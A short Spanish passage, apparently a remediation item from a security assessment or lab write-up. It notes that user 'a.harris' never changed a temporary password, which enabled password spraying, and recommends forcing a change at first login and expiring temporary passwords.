   `a.harris` nunca cambió su contraseña temporal, lo que permitió el password spraying. Implementar una política que **fuerce** el cambio en el primer inicio de sesión y **cadue** la contraseña temporal.

